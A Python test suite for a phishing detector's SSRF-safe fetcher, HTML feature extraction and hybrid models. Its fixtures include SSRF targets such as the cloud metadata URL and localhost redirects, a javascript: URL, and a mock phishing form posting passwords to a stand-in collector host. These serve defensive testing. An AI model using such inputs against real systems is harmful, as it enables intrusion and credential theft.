"""Comprehensive tests for SSRF-safe fetching, static HTML extraction, Hybrid models, and external eval."""

from __future__ import annotations

import http.client
import socket
import ssl
from pathlib import Path
from unittest.mock import patch

import numpy as np
import pandas as pd
import pytest

from phishguard.config import HYBRID_MODELS_DIR, METRICS_DIR
from phishguard.external_eval import categorize_url_structure, evaluate_external_dataset
from phishguard.features import HYBRID_FEATURES, URL_ONLY_FEATURES, validate_feature_schema, validate_url
from phishguard.inference import scan_url_hybrid
from phishguard.safe_fetcher import (
    FetchSecurityError,
    SafeFetchResult,
    is_public_routable_ip,
    resolve_and_validate_host,
    safe_fetch_html,
)
from phishguard.webpage_features import extract_hybrid_features, extract_webpage_features_from_html


# ---------------------------------------------------------------------------
# 1. URL Validation & IP/Host Prohibitions
# ---------------------------------------------------------------------------

def test_url_validation_valid_and_ip_and_prohibited() -> None:
    assert validate_url("http://example.com").is_valid
    assert validate_url("https://example.com/path?a=1").is_valid
    assert validate_url("http://93.184.216.34/login").is_valid
    assert not validate_url("not-a-url").is_valid
    assert not validate_url("ftp://example.com/file").is_valid
    assert not validate_url("javascript:alert(1)").is_valid
    assert not validate_url("http://localhost/admin").is_valid

    assert is_public_routable_ip("93.184.216.34")
    assert not is_public_routable_ip("127.0.0.1")
    assert not is_public_routable_ip("10.0.0.1")
    assert not is_public_routable_ip("172.16.0.5")
    assert not is_public_routable_ip("192.168.1.10")
    assert not is_public_routable_ip("169.254.169.254")
    assert not is_public_routable_ip("::1")
    assert not is_public_routable_ip("::ffff:127.0.0.1")


def test_safe_fetch_blocks_localhost_and_private_ips() -> None:
    res_local = safe_fetch_html("http://localhost:8080/")
    assert not res_local.success
    assert res_local.blocked_by_security

    for priv in ("http://127.0.0.1/", "http://10.0.0.5/", "http://192.168.1.1/", "http://169.254.169.254/latest/meta-data/"):
        r = safe_fetch_html(priv)
        assert not r.success
        assert r.blocked_by_security


# ---------------------------------------------------------------------------
# 2. SSRF Fetcher Security Tests (DNS, Redirects, Size, Content-Type, TLS, Timeout)
# ---------------------------------------------------------------------------

def _fake_resolver_private(*args, **kwargs):
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 80))]


def _fake_resolver_public(*args, **kwargs):
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 80))]


def test_dns_resolution_to_private_ip_blocked() -> None:
    with pytest.raises(FetchSecurityError, match="prohibited"):
        resolve_and_validate_host("evil-rebind.example.com", 80, resolver=_fake_resolver_private)

    r = safe_fetch_html("https://evil-rebind.example.com/", resolver=_fake_resolver_private)
    assert not r.success
    assert r.blocked_by_security


def test_redirect_to_localhost_and_private_ip_blocked() -> None:
    with patch("phishguard.safe_fetcher._single_hop_request") as mock_hop:
        mock_hop.return_value = (302, {"location": "http://127.0.0.1/admin"}, b"")
        r1 = safe_fetch_html("https://example.com/")
        assert not r1.success
        assert r1.blocked_by_security

        mock_hop.return_value = (302, {"location": "http://192.168.1.1/router"}, b"")
        r2 = safe_fetch_html("https://example.com/")
        assert not r2.success
        assert r2.blocked_by_security


def test_excessive_redirects_blocked() -> None:
    with patch("phishguard.safe_fetcher._single_hop_request") as mock_hop:
        mock_hop.return_value = (302, {"location": "https://example.com/hop"}, b"")
        r = safe_fetch_html("https://example.com/", max_redirects=2)
        assert not r.success
        assert r.blocked_by_security
        assert "redirects" in r.error_reason.lower()


def test_oversized_and_non_html_responses_blocked() -> None:
    class _FakeResp:
        def __init__(self, headers, chunks):
            self.status = 200
            self._headers = headers
            self._chunks = list(chunks)

        def getheaders(self):
            return list(self._headers.items())

        def read(self, _n):
            return self._chunks.pop(0) if self._chunks else b""

    # Non-HTML Content-Type
    with patch("phishguard.safe_fetcher._PinnedHTTPConnection") as mock_conn_cls:
        inst = mock_conn_cls.return_value
        inst.getresponse.return_value = _FakeResp({"Content-Type": "application/pdf"}, [b"%PDF-1.4"])
        r_pdf = safe_fetch_html("http://example.com/doc.pdf", resolver=_fake_resolver_public)
        assert not r_pdf.success
        assert r_pdf.blocked_by_security

    # Oversized body via Content-Length
    with patch("phishguard.safe_fetcher._PinnedHTTPConnection") as mock_conn_cls:
        inst = mock_conn_cls.return_value
        inst.getresponse.return_value = _FakeResp(
            {"Content-Type": "text/html", "Content-Length": "99999999"},
            [b"<html>"],
        )
        r_big = safe_fetch_html("http://example.com/big.html", max_bytes=1024, resolver=_fake_resolver_public)
        assert not r_big.success
        assert r_big.blocked_by_security

    # Oversized streamed body without Content-Length
    with patch("phishguard.safe_fetcher._PinnedHTTPConnection") as mock_conn_cls:
        inst = mock_conn_cls.return_value
        inst.getresponse.return_value = _FakeResp(
            {"Content-Type": "text/html"},
            [b"A" * 600, b"B" * 600],
        )
        r_stream = safe_fetch_html("http://example.com/stream.html", max_bytes=1024, resolver=_fake_resolver_public)
        assert not r_stream.success
        assert r_stream.blocked_by_security


def test_connection_timeout_and_tls_failure_handled_safely() -> None:
    with patch("phishguard.safe_fetcher._single_hop_request", side_effect=TimeoutError("timed out")):
        r_to = safe_fetch_html("https://example.com/")
        assert not r_to.success
        assert not r_to.blocked_by_security
        assert "TimeoutError" in r_to.error_reason

    with patch("phishguard.safe_fetcher._single_hop_request", side_effect=ssl.SSLCertVerificationError("bad cert")):
        r_tls = safe_fetch_html("https://expired.example.com/")
        assert not r_tls.success
        assert r_tls.blocked_by_security
        assert "TLS" in r_tls.error_reason


# ---------------------------------------------------------------------------
# 3. Static HTML Webpage Feature Extraction & Structural Categorization
# ---------------------------------------------------------------------------

def test_webpage_extraction_forms_iframes_and_malformed_html() -> None:
    html = """<!doctype html>
    <html><head>
      <title>Acme Bank Login Portal</title>
      <meta name="description" content="Sign in">
      <meta name="viewport" content="width=device-width">
      <link rel="icon" href="/favicon.ico">
      <link rel="stylesheet" href="/app.css">
    </head><body>
      <form action="https://evil-collector.net/steal" method="post">
        <input type="hidden" name="csrf" value="abc">
        <input type="password" name="pw">
        <button type="submit">Pay Now</button>
      </form>
      <iframe src="https://tracker.example.net"></iframe>
      <img src="/logo.png">
      <a href="/home">Home</a>
      <a href="#">Empty</a>
      <a href="https://twitter.com/acme">Twitter</a>
      <script>window.open('x');</script>
      <footer>&copy; 2026 Acme Bank</footer>
    """  # intentionally unclosed tags (malformed HTML)

    feats = extract_webpage_features_from_html(html, "https://www.acmebank.com/login", had_redirect=1, self_redirect=0)
    assert feats["HasTitle"] == 1
    assert feats["HasDescription"] == 1
    assert feats["IsResponsive"] == 1
    assert feats["HasFavicon"] == 1
    assert feats["HasPasswordField"] == 1
    assert feats["HasHiddenFields"] == 1
    assert feats["HasExternalFormSubmit"] == 1
    assert feats["HasSubmitButton"] == 1
    assert feats["NoOfiFrame"] == 1
    assert feats["NoOfImage"] == 1
    assert feats["NoOfCSS"] == 1
    assert feats["NoOfJS"] == 1
    assert feats["NoOfSelfRef"] == 1
    assert feats["NoOfEmptyRef"] == 1
    assert feats["NoOfExternalRef"] == 1
    assert feats["HasSocialNet"] == 1
    assert feats["HasCopyrightInfo"] == 1
    assert feats["Bank"] == 1
    assert feats["Pay"] == 1
    assert feats["NoOfPopup"] == 1
    assert feats["NoOfURLRedirect"] == 1
    assert feats["NoOfSelfRedirect"] == 0
    assert feats["DomainTitleMatchScore"] > 50.0


def test_webpage_extraction_minimal_html_and_failed_fetch_never_fabricates() -> None:
    empty_feats = extract_webpage_features_from_html("<div>plain</div>", "https://example.com")
    assert empty_feats["HasTitle"] == 0
    assert empty_feats["HasPasswordField"] == 0
    assert empty_feats["NoOfiFrame"] == 0

    def _fail_fetcher(url: str) -> SafeFetchResult:
        return SafeFetchResult(
            success=False, initial_url=url, final_url=url, http_status=None,
            redirect_count=0, had_redirect=0, self_redirect=0, content_type="",
            bytes_read=0, html_text=None, error_reason="Simulated timeout",
        )

    res = extract_hybrid_features("https://example.com", fetcher=_fail_fetcher)
    assert res.webpage_features is None
    assert res.hybrid_features_df is None
    assert "All 27 HTML Features" in res.unavailable_features


def test_url_structure_categories() -> None:
    assert categorize_url_structure("https://www.example.com") == "root_domain"
    assert categorize_url_structure("https://www.example.com/about") == "shallow_path"
    assert categorize_url_structure("https://www.example.com/a/b/c") == "deep_path"
    assert categorize_url_structure("https://www.example.com/login?user=1&token=abc") == "query_heavy"
    assert categorize_url_structure("https://www.example.com/" + "a" * 90) == "long_url"


# ---------------------------------------------------------------------------
# 4. Hybrid Model Compatibility, Inference & External Evaluation Framework
# ---------------------------------------------------------------------------

def test_hybrid_models_schema_and_safe_mocked_inference() -> None:
    if not (HYBRID_MODELS_DIR / "xgboost.joblib").exists():
        pytest.skip("Hybrid models not yet trained.")

    from phishguard.hybrid_modeling import load_saved_hybrid_pipeline

    pipe, meta = load_saved_hybrid_pipeline("xgboost")
    assert len(meta["feature_names"]) == 46
    assert meta["feature_names"] == HYBRID_FEATURES
    assert meta["label_mapping"] == {"0": "Phishing", "1": "Legitimate"}

    # Failed fetch must report hybrid_available=False (never fabricate features)
    def _fail_fetch(u: str) -> SafeFetchResult:
        return SafeFetchResult(
            success=False, initial_url=u, final_url=u, http_status=None,
            redirect_count=0, had_redirect=0, self_redirect=0, content_type="",
            bytes_read=0, html_text=None, error_reason="Simulated failure",
        )

    fail_res = scan_url_hybrid("https://example.com", model_key="xgboost", fetcher=_fail_fetch)
    assert not fail_res.hybrid_available
    assert fail_res.predicted_label is None
    assert fail_res.distribution_shift_status == "webpage_fetch_unavailable"

    # Successful static HTML fetch runs full 46-feature prediction + SHAP + conformal
    sample_html = (
        "<html><head><title>Southbank Mosaics</title><meta name='description' content='Art'>"
        "<meta name='viewport' content='width=device-width'><link rel='icon' href='/i.ico'>"
        "<link rel='stylesheet' href='/s.css'></head><body>"
        "<a href='/work'>Work</a><a href='https://instagram.com/southbank'>IG</a>"
        "<footer>&copy; Southbank Mosaics</footer></body></html>"
    )

    def _ok_fetch(u: str) -> SafeFetchResult:
        return SafeFetchResult(
            success=True, initial_url=u, final_url=u, http_status=200,
            redirect_count=0, had_redirect=0, self_redirect=0, content_type="text/html",
            bytes_read=len(sample_html), html_text=sample_html,
        )

    ok_res = scan_url_hybrid("https://www.southbankmosaics.com", model_key="xgboost", alpha=0.05, fetcher=_ok_fetch)
    assert ok_res.hybrid_available
    assert ok_res.predicted_label in (0, 1)
    assert ok_res.extraction.hybrid_features_df is not None
    validate_feature_schema(ok_res.extraction.hybrid_features_df, HYBRID_FEATURES)
    assert len(ok_res.shap_explanation["contributions"]) == 46


def test_external_evaluation_deduplication_and_slicing(tmp_path: Path) -> None:
    if not (METRICS_DIR / "metrics_url_only.json").exists():
        pytest.skip("URL-only models not yet trained.")

    ext_csv = tmp_path / "ext_sample.csv"
    pd.DataFrame(
        [
            {"url": "https://www.southbankmosaics.com", "label": 1, "source": "UCI-Dup-Test", "collection_date": "2026-12-26", "category": "art"},
            {"url": "https://nonexistent-unit-test-legit-991.org", "label": 1, "source": "Synthetic-Test", "collection_date": "2026-12-26", "category": "org"},
            {"url": "https://nonexistent-unit-test-legit-991.org/docs/guide", "label": 1, "source": "Synthetic-Test", "collection_date": "2026-12-26", "category": "docs"},
            {"url": "http://198.98.58.250/login?a=1&b=2&c=3", "label": 0, "source": "Synthetic-Test", "collection_date": "2026-12-26", "category": "phish"},
            {"url": "javascript:alert(1)", "label": 0, "source": "Synthetic-Test", "collection_date": "2026-12-26", "category": "bad"},
        ]
    ).to_csv(ext_csv, index=False)

    rep = evaluate_external_dataset(ext_csv, model_key="xgboost", save_report=False)
    assert rep["exclusions"]["overlap_with_uci"] == 1
    assert rep["exclusions"]["invalid_syntax"] == 1
    assert rep["evaluated_rows"] == 3
    assert "root_domain" in rep["by_url_structure"]
    assert "deep_path" in rep["by_url_structure"]
    assert "query_heavy" in rep["by_url_structure"]


def test_streamlit_hybrid_mode_smoke() -> None:
    if not (HYBRID_MODELS_DIR / "xgboost.joblib").exists():
        pytest.skip("Hybrid models not yet trained.")

    from streamlit.testing.v1 import AppTest
    from phishguard.config import PROJECT_ROOT

    at = AppTest.from_file(str(PROJECT_ROOT / "app" / "streamlit_app.py"), default_timeout=30)
    at.run()
    at.sidebar.radio[0].set_value("2. URL Scanner").run()
    assert not at.exception
    at.radio[0].set_value("Hybrid Scan (URL + Safe Static HTML)").run()
    assert not at.exception
